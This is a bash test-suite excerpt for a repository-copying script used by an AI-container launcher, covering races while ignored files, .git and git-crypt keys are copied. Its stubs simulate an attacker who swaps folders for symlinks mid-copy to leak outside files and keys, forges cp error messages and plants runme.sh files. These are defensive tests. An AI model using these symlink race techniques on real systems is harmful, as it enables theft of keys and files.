world limited; g "$O" gc -q; stub 'ulimit -S -f >> "$TMP/limits"; exec "$REAL" "$@"'; printf 'x\n' > "$O/1.env"; with_stub
is "limited: each cp knows how much it may write" "0 1024 262144 4096 unlimited" "$RC $(LC_ALL=C sort -u "$TMP/limits" | tr '\n' ' ' | sed 's/ $//')"
# What is removed is what was made, wherever its path leads by then.
world undone; printf 'x\n' > "$O/1.env"; mkdir "$TMP/copies/keep"; printf 'mine\n' > "$TMP/copies/keep/f"
stub "[[ \"\$*\" != *1.env* ]] || { mv '$TMP/copies/$(( RUNS + 1 ))/undone' '$TMP/copies/was'; ln -s '$TMP/copies/keep' '$TMP/copies/$(( RUNS + 1 ))/undone'; exit 1; }; exec \"\$REAL\" \"\$@\""
with_stub
is "undone: a copy that fails, and its path is a link by then" "5 mine  1" "$RC $(cat "$TMP/copies/keep/f") $(ls -A "$TMP/copies/was") $(grep -c '^ERROR: something else is in the place of the copy by now, and stays as it is: ' "$TMP/err")"
stub "[[ \"\$*\" != *1.env* ]] || { mv '$TMP/copies/$(( RUNS + 1 ))/undone' '$TMP/copies/was2'; mkdir '$TMP/copies/$(( RUNS + 1 ))/undone'; printf 'mine\n' > '$TMP/copies/$(( RUNS + 1 ))/undone/f'; exit 1; }; exec \"\$REAL\" \"\$@\""
with_stub
is "undone: and another folder" "5 mine  1 0" "$RC $(cat "$C/f") $(ls -A "$TMP/copies/was2") $(grep -c '^ERROR: something else is in the place of the copy by now, and stays as it is: ' "$TMP/err") $(grep -c 'half a copy is left' "$TMP/err")"
stub 'exec "$REAL" "$@"'
# macOS's cp prints a name as it is. So one can have a message of cp's in it.
if [[ "$(id -u)" != 0 ]]; then
  world forged; stub 'exec "$REAL" "$@"'; mkdir "$O/ignored"; printf 'x\n' > "$O/ignored/good"
  for f in 'No space left on device' 'No such file or directory' 'Bad moon rising'; do printf 'x\n' > "$O/ignored/x: $f"$'\n'"cp: y"; done; chmod 000 "$O/ignored/x"*
  make
  is "forged: names with a message of cp's in them are files that cannot be read" "0 good 1" "$RC $(ls -A "$C/ignored" 2>/dev/null) $(grep -c '^WARNING: ignored files that could not be read, or whose path is too long in the copy, are not there' "$TMP/err")"
  chmod 644 "$O/ignored/x"*
  make
  is "forged: and come where they can be" "0 4" "$RC $(find "$C/ignored" -type f -print0 | tr -dc '\000' | wc -c | tr -d ' ')"
else skip "forged: root may read everything"; fi

if command -v chflags >/dev/null 2>&1; then
  full; world locked_half; mkdir "$O/ignored"; printf 'x\n' > "$O/ignored/1"; chflags uchg "$O/ignored/1"
  stub '"$REAL" "$@" || exit; case "$*" in *ignored*) echo "cp: x: No space left on device" >&2; exit 1 ;; esac'
  with_stub
  refused "locked: half a copy with a locked file in it" 1 "" "No space left on device"; not_full
  # A link that is locked, in a folder that changes once: it goes, and comes again.
  world locked_link; mkdir "$O/ignored"; ln -s 2 "$O/ignored/l"; chflags -h uchg "$O/ignored/l"
  stub '"$REAL" "$@" || exit; [[ "$*" != *./l\ * || -e "$TMP/locked_link" ]] || { : > "$TMP/locked_link"; : > "$O/ignored/tmp_a"; rm -f "$O/ignored/tmp_a"; }'
  CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
  [[ -e "$TMP/locked_link" ]] || fail "locked: the premise, the folder changed"
  is "locked: a link that came while its folder changed" "0 2 " "$RC $(readlink "$C/ignored/l") $(said)"
fi

# macOS has access lists too, and one can say that a file may not be removed. cp takes it
# along where it does not share the file's blocks, as between two disks. What a link leads
# to keeps its own.
: > "$TMP/denied"
if /bin/chmod +a 'everyone deny delete' "$TMP/denied" 2>/dev/null; then
  world denied; mkdir -p "$O/ignored/lib" "$OUTSIDE/denied/d"; for f in ignored/1 x.env .git/hooks/post-merge ../../outside/denied/f; do printf 'x\n' > "$O/$f"; done; printf 'LEAK\n' > "$OUTSIDE/denied/leak"; printf 'mine\n' > "$O/ignored/lib/2"
  denied=("$O/ignored/1" "$O/x.env" "$O/.git/hooks/post-merge" "$OUTSIDE"/denied/{f,d,leak}); /bin/chmod +a 'everyone deny delete' "${denied[@]}"
  ln -s "$OUTSIDE/denied/f" "$O/ignored/lib/f"; ln -s "$OUTSIDE/denied/d" "$O/ignored/lib/d"; ln -s "$O/x.env" "$O/ignored/lib/x"; WATCH=("$OUTSIDE/denied")
  stub '[[ "$1" != -c ]] || exit 64; exec "$REAL" "$@"'
  with_stub
  stands "denied: files with a list that says so"
  rm -rf "${C:?}" 2>/dev/null; [[ ! -e "$C" ]] && pass "denied: the copy can be removed" || fail "denied: the copy cannot be removed: $(find "$C" -type f | head -n 3 | tr '\n' ' ')"
  is "denied: what is not the copy's has its list as before" "${#denied[@]}" "$(ls -led "${denied[@]}" | awk '/deny delete/ { n++ } END { print n + 0 }')"
  # One that came through a link, for a moment, has to go again.
  stub '[[ "$1" != -c ]] || exit 64
case "$* " in *"./2 "*) if [[ ! -e "$TMP/was_denied" ]]; then : > "$TMP/was_denied"
  mv "$O/ignored/lib/2" "$O/2.was"; ln -s "$TMP/outside/denied/leak" "$O/ignored/lib/2"; "$REAL" "${@/#-PR/-LR}"; rm -f "$O/ignored/lib/2"; mv "$O/2.was" "$O/ignored/lib/2"; exit; fi ;; esac
exec "$REAL" "$@"'
  CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
  [[ -e "$TMP/was_denied" ]] || fail "denied: the premise, a name was exchanged"
  is "denied: one that came through a link goes again" "0 mine NOTE: ignored links into the original are not in the copy, nor to a folder above it: ignored/lib/x " "$RC $(cat "$C/ignored/lib/2") $(leaks)$(said)"
  /bin/chmod -N "$TMP/denied" "${denied[@]}"
else skip "denied: no such lists here"; fi

# What came of a folder that changed, and cannot be removed, may be anything.
world not_undone; mkdir "$O/ignored"; printf 'x\n' > "$O/ignored/2"; printf 'x\n' > "$O/ignored/3"; stub 'exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$(command -v rm)," "$TMP/stub/cp" | sed 's,^exec .*,case "$*" in */ignored/2*) exit 1 ;; esac; exec "$REAL" "$@",' > "$TMP/stub/rm"; chmod +x "$TMP/stub/rm"
stub 'case "${!#}" in */ignored/) : > "$O/ignored/tmp_a"; rm -f "$O/ignored/tmp_a" ;; esac; exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}/stub/rm"
refused "not_undone: a file that came while its folder changed, and cannot be removed" 5 "" "cannot be taken away"

# git packs the original's objects between cp's look at the packs and at the
# single files, so that cp finds them in neither place.
world packed_meanwhile; commit_in "$O" b.txt; g "$O" push -q origin main
stub 'if [[ "$*" == */objects/* && ! -e "$TMP/packed" ]]; then : > "$TMP/packed"; git -C "$O" gc -q --prune=now; fi; exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the gc changed the original, not the script
[[ -e "$TMP/packed" ]] || fail "packed_meanwhile: the premise, cp was asked for the objects"
stands "packed_meanwhile: git gc in the original while its objects are copied"
is "packed_meanwhile: and nothing is missing" "" "$(c fsck --full --no-dangling --no-progress)"
# One file was gone when cp got to it.
world vanished; stub 'if [[ "$*" == *objects* && ! -e "$TMP/vanished" ]]; then : > "$TMP/vanished"; echo "cp: $O/.git/objects/ab/tmp_obj_x: No such file or directory" >&2; exit 1; fi; exec "$REAL" "$@"'
with_stub
stands "vanished: a file git took away while the objects are copied"
printf 'x\n' > "$O/1.env"; stub '"$REAL" "$@" || exit; case "$*" in *1.env*) echo "cp: $O/2.env: No such file or directory" >&2; exit 1 ;; esac'
with_stub
stands "vanished: an ignored file that went meanwhile"

# Each message of a cp counts for itself, and one that ends without a word has failed.
world cp_says; printf 'x\n' > "$O/1.env"
says() { stub '"$REAL" "$@" || exit; case "$*" in *1.env*) '"$1"' ;; esac'; with_stub; }
says 'echo "cp: ./1.env: Bad moon rising" >&2; echo "cp: ./2.env: No such file or directory" >&2; exit 1'
refused "cp_says: a trouble before a file that went" 5 "" "Bad moon rising"
says 'echo "cp: ./1.env: Bad moon rising" >&2; echo "cp: ./2.env: Permission denied" >&2; exit 1'
refused "cp_says: a trouble before a file that may not be read" 5 "" "Bad moon rising"
says 'echo "cp: ./2.env: Permission denied" >&2; echo "cp: ./1.env: Bad moon rising" >&2; exit 1'
refused "cp_says: a trouble after one" 5 "" "Bad moon rising"
says 'exit 1'
refused "cp_says: nothing, and a status" 5 "" "ignored files"
says 'kill -KILL $$'
refused "cp_says: nothing, since it was ended" 5 "" "ignored files"
says 'echo "cp: ./2.env: No such file or directory" >&2; kill -KILL $$'
refused "cp_says: something harmless, and then it was ended" 5 "" "ignored files"
says 'echo "cp: ./1.env: No such file or directory" >&2; exit 1'
stands "cp_says: that a file went, each time"
[[ ! -e "$C/1.env" && "$(said)" == "WARNING: "*"kept changing"* ]] && pass "cp_says: then it is left out, and said" || fail "cp_says: then it is left out, and said: $(said), $(ls "$C/1.env" 2>&1)"

# uutils' cp, in some versions, puts the system's number for a trouble after its words.
says 'echo "cp: '"'./2.env' -> './x/2.env'"': Permission denied (os error 13)" >&2; exit 1'
stands "cp_says: with a number, that a file may not be read"
[[ "$(said)" == "WARNING: ignored files that could not be read"*2.env* ]] && pass "cp_says: which is said" || fail "cp_says: which is said: $(said)"
says '[[ -e "$TMP/numbered" ]] || { : > "$TMP/numbered"; echo "cp: cannot stat ./1.env: No such file or directory (os error 2)" >&2; exit 1; }'
stands "cp_says: with a number, that a file went"

# A stat that leaves out the fraction of the time, as uutils' did: a name that is exchanged
# in the very second in which its folder changed before is seen all the same.
world whole_seconds; mkdir -p "$O/ignored" "$OUTSIDE/seconds"; printf 'mine\n' > "$O/ignored/2"; printf 'LEAK\n' > "$OUTSIDE/seconds/leak"
stub 'case "$* " in *"./2 "*) if [[ ! -e "$TMP/second" ]]; then
  printf -v now "%(%s)T" -1; until printf -v then "%(%s)T" -1; [[ "$then" != "$now" ]]; do sleep 0.01; done; : > "$TMP/second"; : > "$O/ignored/tmp_a"; rm -f "$O/ignored/tmp_a"
elif [[ ! -e "$TMP/seconds" ]]; then : > "$TMP/seconds"
  mv "$O/ignored/2" "$O/ignored/2.was"; ln -s "$TMP/outside/seconds/leak" "$O/ignored/2"; "$REAL" "${@/#-PR/-LR}"; rm -f "$O/ignored/2"; mv "$O/ignored/2.was" "$O/ignored/2"; exit; fi ;; esac
exec "$REAL" "$@"'
for f in stat gnustat; do
  ! command -v "$f" >/dev/null || { sed "s,^REAL=[^ ]*,REAL=$(command -v "$f")," "$TMP/stub/cp" | sed '/^case /,$d'; printf 'set -o pipefail; "$REAL" "$@" | sed "s/\\\\([0-9]\\\\)\\\\.[0-9]*/\\\\1/"\n'; } > "$TMP/stub/$f"
done; chmod +x "$TMP/stub/"*
is "whole_seconds: the premise, no fraction" "" "$(PATH="$TMP/stub:$PATH"; { stat -c '%i %.9Z %a' / 2>/dev/null || stat -f '%i %Fc %Lp' /; } | grep -F .)"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}"/stub/{stat,gnustat}; [[ -e "$TMP/seconds" ]] || fail "whole_seconds: the premise, a name was exchanged"
is "whole_seconds: nothing of what the link led to is in the copy" "0 mine " "$RC $(cat "$C/ignored/2") $(leaks)$(said)"

# An agent in another container turns a folder while cp is about to read in it.
world turned; mkdir -p "$O/.git/git-crypt/keys" "$O/pkg" "$O/late" "$OUTSIDE/turned"; printf 'key\n' > "$O/.git/git-crypt/keys/key"
commit_in "$O" pkg/tracked; commit_in "$O" late/tracked; g "$O" push -q origin main; for f in pkg/1.env late/2.env; do printf 'mine\n' > "$O/$f"; done
for f in key 1.env 2.env; do printf 'LEAK\n' > "$OUTSIDE/turned/$f"; done
turn='turn() { [[ -e "$1.was" ]] || { mv "$1" "$1.was"; ln -s "$TMP/outside/turned" "$1"; }; }'
stub "$turn"'
case "$*" in *git-crypt*) turn "$O/.git/git-crypt/keys" ;; *1.env*) turn "$O/pkg" ;; esac; exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$(command -v mkdir)," "$TMP/stub/cp" | sed 's,^case .*,case "$*" in */.ai-containers*) turn "$O/late" ;; esac; exec "$REAL" "$@",' > "$TMP/stub/mkdir"; chmod +x "$TMP/stub/mkdir"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stubs changed it
rm -f "${TMP:?}/stub/mkdir"
for f in .git/git-crypt/keys pkg late; do [[ -L "$O/$f" ]] || fail "turned: the premise, $f was turned"; done
swept "turned: folders that become links while they are copied" 'git-crypt' 'late' 'pkg'
for f in pkg/1.env late/2.env .git/git-crypt/keys/key; do no_file "turned: nothing is taken from there" "$f"; done

# The whole .git, exchanged for a link once the script has found it: what that leads to lies
# elsewhere, whatever its name says.
world git_turned; git clone -q "$R" "$OUTSIDE/turned.d" 2>/dev/null; cp -Rp "$OUTSIDE/turned.d/.git" "$OUTSIDE/turned.git"; mkdir "$OUTSIDE/turned.git/git-crypt"; printf 'LEAK\n' > "$OUTSIDE/turned.git/git-crypt/key"
stub '[[ -e "$O/.git.was" ]] || { mv "$O/.git" "$O/.git.was"; ln -s "$TMP/outside/turned.git" "$O/.git"; }; exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
[[ -L "$O/.git" ]] || fail "git_turned: the premise, it was turned"
refused "git_turned: .git becomes a link that leads out" 5 "" "leads out of the original"
is "git_turned: nothing of it is in a copy" "" "$(leaks)"

# What was looked at has to be what is copied from: the folder, or the directory that has the
# branches, is another one from the first cp on, but for the moment in which git reads the
# settings where they stand.
turns() {  # <path> <what a link in its place leads to>
  printf 'turn() { mv "%s" "%s.was" && ln -s "%s" "%s"; }\nback() { rm -f "%s" && mv "%s.was" "%s"; }\n' "$1" "$1" "$2" "$1" "$1" "$1" "$1" > "$TMP/turn.sh"
  stub '[[ -e "$TMP/turned_once" ]] || { : > "$TMP/turned_once"; . "$TMP/turn.sh"; turn; }; exec "$REAL" "$@"'
  printf '#!/usr/bin/env bash\n[[ "$*" == *--show-scope* ]] || exec "%s" "$@"\n. "%s/turn.sh"; back; "%s" "$@"; rc=$?; turn; exit $rc\n' "$(command -v git)" "$TMP" "$(command -v git)" > "$TMP/stubgit/git"
  rm -f "${TMP:?}/turned_once"; WAS="$PATH" CHANGED_WAS=$CHANGED FAILS_WAS=$fails; PATH="$TMP/stubgit:$PATH"; with_stub >/dev/null; PATH="$WAS" CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stubs changed it
  [[ -L "$1" ]] || fail "turns: the premise, $1 was turned"
}
other="$TMP/orig/others"; world turns_main; g "$O" worktree add -q "$TMP/orig/turns_wt" -b wt-x; main="$O"; O="$TMP/orig/turns_wt"
turns "$main/.git" "$other/.git"
is "turns: a linked worktree's main repository, after it was found: nothing of another is copied" "no " "$([[ "$RC" == 0 ]] || echo no) $(leaks | head -n 3 | tr '\n' ' ')"
world turns_original; printf 'x\n' > "$O/1.env"
turns "$O" "$other"
is "turns: the original itself: it is the one that was there at first, and nothing of another is copied" "0 x " "$RC $(cat "$C/1.env" 2>&1) $(leaks | head -n 3 | tr '\n' ' ')"
rm -f "${TMP:?}/stubgit/git"

# What hold() names is the folder that it has opened, also where its path leads elsewhere by
# the time it has a name. By the path that would be compared again, as if nothing were held.
mkdir -p "$TMP/held/one" "$TMP/held/two"
named="$(cd "$TMP/held" && PATH="$TMP/held/bin:$PATH" bash -c '
  '"$(sed -n '/^hold() {/,/^}/p; /^STAT=(/,/^fi$/p' "$SCRIPT" | sed '/^ask() {/,$d')"'
  mkdir bin; for f in stat gnustat; do r="$(command -v "$f")" || continue; printf "#!/bin/sh\n[ -e one.was ] || { mv one one.was; ln -s two one; }\nexec \"%s\" \"\$@\"\n" "$r" > "bin/$f"; chmod +x "bin/$f"; done; hash -r
  hold "$PWD/one" name && [[ -e one.was || "$OSTYPE" != darwin* ]] && printf "%s" "$name"')"
if [[ "$(uname -s)" == Darwin ]]; then what='/.vol/*'; else what='/dev/fd/*'; fi
# shellcheck disable=SC2053  # a pattern
[[ "$named" == $what ]] && pass "held: by a name of its own, whatever comes to its path" || fail "held: by a name of its own, whatever comes to its path: $named"

# Linux gives two changes within a tick the same time. So whoever has asked a folder waits for
# the next one, or a name that another has taken in between would count as the one that was there.
if [[ "$OSTYPE" != darwin* ]]; then
  world pauses; printf 'x\n' > "$O/1.env"; rm -f "${TMP:?}/order"
  for f in sleep cp; do printf '#!/bin/sh\nprintf "%%s\\t%%s\\t%%s\\n" %s "$PPID" "$*" >> "%s/order"\nexec "%s" "$@"\n' "$f" "$TMP" "$(command -v "$f")" > "$TMP/stub/$f"; chmod +x "$TMP/stub/$f"; done
  with_stub; rm -f "${TMP:?}/stub/sleep"; stub 'exec "$REAL" "$@"'
  is "pauses: before the files of each folder are copied" "0 yes " "$RC $(awk -F '\t' '$1 == "sleep" && $3 >= 0.01 { slept[$2] = 1 } $1 == "cp" && $3 !~ /for container/ { n++; if (!($2 in slept)) print $3 } END { if (n > 3) print "yes" }' "$TMP/order" | tr '\n' ' ')"
else skip "pauses: macOS gives each change a time of its own"; fi

# One further up, turned after the folder in it was entered for the first time: that one
# does not change at all, but the second way to it leads elsewhere.
world turned_above; mkdir -p "$O/ignored/above/a/b" "$OUTSIDE/above/a/b"; printf 'mine\n' > "$O/ignored/above/a/b/f"; printf 'LEAK\n' > "$OUTSIDE/above/a/b/f"
stub 'want='"$(number "$O/ignored/above/a/b" | cut -d' ' -f2)"'; got="$({ "$REAL" -c %i - <&0 || "$REAL" -f %i <&0; for a; do [[ "$a" != /dev/fd/* ]] || "$REAL" -L -c %i "$a" || "$REAL" -L -f %i "$a"; done; } 2>/dev/null)"
if [[ " ${got//$'"'\n'"'/ } " == *" $want "* && ! -e "$O/ignored/above.was" ]]; then mv "$O/ignored/above" "$O/ignored/above.was"; ln -s "$TMP/outside/above" "$O/ignored/above"; fi; exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$STAT," "$TMP/stub/cp" > "$TMP/stub/stat"; chmod +x "$TMP/stub/stat"; stub 'exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}/stub/stat"; [[ -L "$O/ignored/above" ]] || fail "turned_above: the premise, it was turned"
swept "turned_above: a folder further up becomes a link after the first look" 'ignored/above/a/b'

# The same for one name, exchanged for a link between a cp's look at it and its reading:
# what cp gets then is what the link leads to, and the name is back when it ends. Once
# for each, so that a second try finds them quiet.
world exchanged; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main
i="$(lfs_name 'mine\n')"; mkdir -p "$O"/ignored/1/2/3/4/5/6 "$O/.git/git-crypt/keys" "$O/.git/lfs/objects/${i%/*}" "$O/.git/modules/lib/git-crypt/keys" "$OUTSIDE/exchanged"; printf '[x]\n\ty = LEAK\n' > "$OUTSIDE/exchanged/file"; printf 'LEAK\n' > "$OUTSIDE/exchanged/name-LEAK"
object="$(git -C "$O" rev-parse HEAD)"; object=".git/objects/${object:0:2}/${object:2}"; [[ -f "$O/$object" ]] || fail "exchanged: the premise, a single object"
g "$O" config extensions.worktreeConfig true; printf '[x]\n\ty = mine\n' > "$O/.git/config.worktree"
printf 'its.env\n' > "$O/.git/info/exclude"; exchanged=(.git/config.worktree top.env ignored/1/one ignored/1/2/3/4/5/six .git/info/exclude .git/git-crypt/keys/default ".git/lfs/objects/$i" .git/modules/lib/git-crypt/keys/other "$object")
for f in "${exchanged[@]}"; do [[ -e "$O/$f" ]] || printf 'mine\n' > "$O/$f"; done; printf 'deep\n' > "$O/ignored/1/2/3/4/5/6/seven"; mkdir "$TMP/done"
stub 'exchange() { # <path> <what a link in its place leads to>
  : > "$TMP/done/${1//\//_}"; mv "$O/$1" "$O/$1.was"; ln -s "$2" "$O/$1"
  "$REAL" "${@:3}"; rc=$?; rm -f "$O/$1"; mv "$O/$1.was" "$O/$1"; exit "$rc"
}
args=("${@/#-PR/-LR}"); out="$TMP/outside/exchanged"
for f in '"$(printf '%q ' "${exchanged[@]}")"'; do
  dir="${f%/*}/"; [[ "$f" == */* ]] || dir=""; dir="${dir#.git/}"
  case "$* " in *"./${f##*/} "*"$dir"*|*"./${f##*/} "*pointer*|*"./info "*exclude*) [[ -e "$TMP/done/${f//\//_}" ]] || exchange "$f" "$out/file" "${args[@]}" ;; esac
done
# A folder below the one that is copied.
case "$* " in *"./5 "*|*"./six "*) [[ -e "$TMP/done/ignored_1_2_3_4_5_6" ]] || exchange ignored/1/2/3/4/5/6 "$out" "${args[@]}" ;; esac
exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
is "exchanged: names that are links while cp reads them: nothing of it is in the copy" "0 " "$RC $(leaks | tr '\n' ' ')"
is "exchanged: they are what they were" "mine mine mine mine mine mine deep" \
  "$(for f in top.env ignored/1/one ignored/1/2/3/4/5/six .git/git-crypt/keys/default ".git/lfs/objects/$i" .git/modules/lib/git-crypt/keys/other ignored/1/2/3/4/5/6/seven; do cat "$C/$f" 2>&1; done | tr '\n' ' ' | sed 's/ $//')"
is "exchanged: a setting is" "mine" "$(s x.y)"
is "exchanged: and nothing is said, since the second try found them quiet" "" "$(said)"
is "exchanged: and git finds nothing wrong" "" "$(c fsck --full --no-dangling --no-progress)"
is "exchanged: the premise, each of them was" "$(( ${#exchanged[@]} + 1 ))" "$(find "$TMP/done" -type f | wc -l | tr -d ' ')"

# A folder that is replaced, as npm does it, is away for a moment. Here from when its
# place is made until the script waits for the first time.
world replaced; mkdir -p "$O/ignored/pkg" "$O/mixed"; printf 'mine\n' > "$O/ignored/pkg/f"; printf 'mine\n' > "$O/mixed/1.env"; printf 'x\n' > "$O/mixed/untracked"; stub 'exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$(command -v mkdir)," "$TMP/stub/cp" | sed 's,^exec .*,"$REAL" "$@" || exit; case "$*" in */ignored/pkg*) mv "$O/ignored/pkg" "$TMP/away"; : > "$TMP/was_away" ;; */mixed*) [[ ! -d "$O/mixed" ]] || mv "$O/mixed" "$TMP/away2" ;; esac,' > "$TMP/stub/mkdir"
sed "s,^REAL=[^ ]*,REAL=$(command -v sleep)," "$TMP/stub/cp" | sed 's,^exec .*,[[ ! -d "$TMP/away" ]] || mv "$TMP/away" "$O/ignored/pkg"; [[ ! -d "$TMP/away2" ]] || mv "$TMP/away2" "$O/mixed"; exec "$REAL" "$@",' > "$TMP/stub/sleep"; chmod +x "$TMP/stub/mkdir" "$TMP/stub/sleep"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stubs changed it
rm -f "${TMP:?}"/stub/{mkdir,sleep}; [[ -e "$TMP/was_away" && -d "$O/mixed" ]] || fail "replaced: the premise, both were away"
is "replaced: a folder that was away for a moment is there, one that git named a file in too, and nothing is said" "mine mine " "$(cat "$C/ignored/pkg/f" "$C/mixed/1.env" 2>&1 | tr '\n' ' ')$(said)"

# One that is never there when its turn comes, although the folder it is in had it. One
# that went before that folder was looked at is no loss.
# Also one that git named a file in, and those of the hooks and of git-crypt. git-lfs may
# take its folders away itself, so of those nothing is said.
world comes_and_goes; mkdir -p "$O"/ignored/{pkg/lib,early} "$O/.git/hooks/lib" "$O/.git/git-crypt/keys" "$O/.git/lfs/objects/ab"; commit_in "$O" mixed/tracked; g "$O" push -q origin main
for f in ignored/pkg/f ignored/pkg/lib/g ignored/early/f mixed/1.env .git/hooks/lib/h .git/hooks/pre-push .git/git-crypt/keys/k .git/lfs/objects/ab/o; do printf 'mine\n' > "$O/$f"; done; stub 'exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$(command -v mkdir)," "$TMP/stub/cp" | sed 's,^exec .*,"$REAL" "$@" || exit; away() { [[ "$all" != *"$1 "* ]] || mv "$O/$2" "$TMP/away.${2//\\//_}"; }; all="$* "; away /ignored/pkg/lib ignored/pkg/lib; away /ignored ignored/early; away /.ai-containers mixed; away /hooks/lib .git/hooks/lib; away /git-crypt/keys .git/git-crypt/keys; away /objects/ab .git/lfs/objects/ab,' > "$TMP/stub/mkdir"; chmod +x "$TMP/stub/mkdir"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}/stub/mkdir"; is "comes_and_goes: the premise, each went" 6 "$(find "$TMP" -maxdepth 1 -name 'away.*' | wc -l | tr -d ' ')"
stands "comes_and_goes: a folder that is away each time"
is "comes_and_goes: what lies beside them is there" "mine mine mixed/tracked " "$(cat "$C/ignored/pkg/f" "$S/hooks/pre-push" "$C/mixed/tracked" | tr '\n' ' ')"
is "comes_and_goes: they are said, of the ignored ones the first and how many, and of the others nothing" ".git/git-crypt/keys .git/hooks/lib mixed and 1 more" \
  "$(sed -n 's,^WARNING: .*/comes_and_goes/,,p' "$TMP/err" | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
is "comes_and_goes: with nothing else" 3 "$(wc -l < "$TMP/err" | tr -d ' ')"

# A whole folder that git named, gone before the one it lay in is looked at, as node_modules
# is while npm ci is at work. Of a file that went so nothing is said: such come and go.
world named_and_gone; mkdir -p "$O/node_modules/x" "$O/pkg/node_modules"; commit_in "$O" pkg/tracked; g "$O" push -q origin main
for f in node_modules/x/f pkg/node_modules/f pkg/1.env gone.env; do printf 'mine\n' > "$O/$f"; done; stub 'exec "$REAL" "$@"'
sed "s,^REAL=[^ ]*,REAL=$(command -v mkdir)," "$TMP/stub/cp" | sed 's,^exec .*,"$REAL" "$@" || exit; [[ "$*" != */named_and_gone/pkg* || -e "$TMP/named" ]] || { "$REAL" "$TMP/named"; mv "$O/node_modules" "$TMP/named/1"; mv "$O/pkg/node_modules" "$TMP/named/2"; rm -f "$O/gone.env"; },' > "$TMP/stub/mkdir"; chmod +x "$TMP/stub/mkdir"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}/stub/mkdir"; [[ -d "$TMP/named/2" && ! -e "$O/gone.env" ]] || fail "named_and_gone: the premise, they went"
stands "named_and_gone: folders and a file that went after git had named them"
is "named_and_gone: what lies beside them is there" "mine" "$(cat "$C/pkg/1.env")"
[[ "$(said)" == "WARNING: not in the copy, since they went while it was made: "*"/orig/named_and_gone/node_modules and 1 more " && "$(wc -l < "$TMP/err")" -eq 1 ]] && pass "named_and_gone: the folders are said, and nothing else" || fail "named_and_gone: the folders are said, and nothing else: $(said)"

# One that goes when its files are copied, just before the modes are asked for. Nine, so that
# the first and the last are asked for together.
world went_late; for f in 1 2 3 4 5 6 7 8 9; do mkdir -p "$O/ignored/n$f"; printf 'x\n' > "$O/ignored/n$f/f"; done; chmod 700 "$O/ignored/n9"; stub 'exec "$REAL" "$@"'
# macOS's stat gets its path then, and ls elsewhere what it is open as.
for f in "$STAT" "$(command -v ls)"; do
  sed "s,^REAL=[^ ]*,REAL=$f," "$TMP/stub/cp" | sed 's,^exec .*,for a; do case "$a $(readlink "$a")" in */ignored/n1/.*|/dev/fd/*/ignored/n1) [[ "$REAL $*" == */stat*/dev/fd/* ]] || mv "$O/ignored/n1" "$TMP/went" ;; esac; done; exec "$REAL" "$@",' > "$TMP/stub/$([[ "$f" == "$STAT" ]] && echo stat || echo ls)"
done; chmod +x "$TMP/stub/"*
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
rm -f "${TMP:?}"/stub/{stat,ls}; [[ -d "$TMP/went" ]] || fail "went_late: the premise, it went"
stands "went_late: a folder that goes before its mode is asked for"
is "went_late: the others have theirs" "x 700" "$(cat "$C/ignored/n9/f") $(p_stat_mode "$C/ignored/n9")"

# The launcher's folder has one name, also where the disk takes others for it.
world other_spelling; mkdir -p "$O/.AI-Containers/sub"; printf 'planted\n' > "$O/.AI-Containers/runme.sh"; printf 'planted\n' > "$O/.AI-Containers/sub/runme.sh"
if [[ "$O/.git" -ef "$O/.GIT" ]]; then
  # In the second round git names the file in it, not the folder.
  printf 'x\n' > "$O/.AI-Containers/note"
  for f in '.AI-Containers/' 'runme.sh'; do
    printf '%s\n' "$f" > "$O/.git/info/exclude"
    make
    stands "other_spelling: .ai-containers by another spelling, where $f is ignored"
    is "other_spelling: nothing of the original's is in it" "" "$(ls -A "$C/.ai-containers")"
  done
else skip "other_spelling: this disk tells x from X"; fi

# Somebody at work all the time, in one folder of the ignored ones, and in that of the keys:
# there is a copy, and what never was quiet is said. A writer by
# himself would pause now and then, so it is each cp from there that finds one at work.
